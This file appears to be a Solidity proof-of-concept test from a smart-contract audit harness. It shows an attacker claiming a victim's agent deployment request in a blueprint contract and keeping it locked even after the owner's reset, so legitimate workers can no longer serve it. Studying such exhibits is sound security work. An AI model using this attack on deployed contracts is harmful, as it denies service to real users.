// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_108_L15_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);

        address victim = address(0xB0B);
        address attacker = address(0xBAD);
        address legitWorker = address(0xC0FFEE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
        nft.mint(victim, 2);

        bytes32 projectA = keccak256("projectA");
        bytes32 projectB = keccak256("projectB");
        bytes32 reqA;
        bytes32 reqB;

        vm.startPrank(victim);
        reqA = blueprint.createAgentWithNFT(projectA, "proposalA", address(0), "app.crestal.network", 2);
        reqB = blueprint.createAgentWithNFT(projectB, "proposalB", address(0), "app.crestal.network", 1);
        vm.stopPrank();

        // Before attack: legitimate worker can claim a normal request.
        vm.prank(legitWorker);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectA, reqA)
        );
        assertTrue(okBefore, "legit worker could not claim before attack");

        // Attacker claims victim's request and withholds proof.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectB, reqB);

        // Owner attempts mitigation through resetAgentCreationStatus.
        blueprint.resetAgentCreationStatus(victim, 1);

        // Assignment remains bound to the attacker.
        (, address boundWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(boundWorker, attacker, "worker assignment was revoked");

        // After attack and owner mitigation, legitimate worker still cannot claim.
        vm.prank(legitWorker);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectB, reqB)
        );
        assertFalse(okAfter, "operation still works after attack and owner mitigation");
    }
}
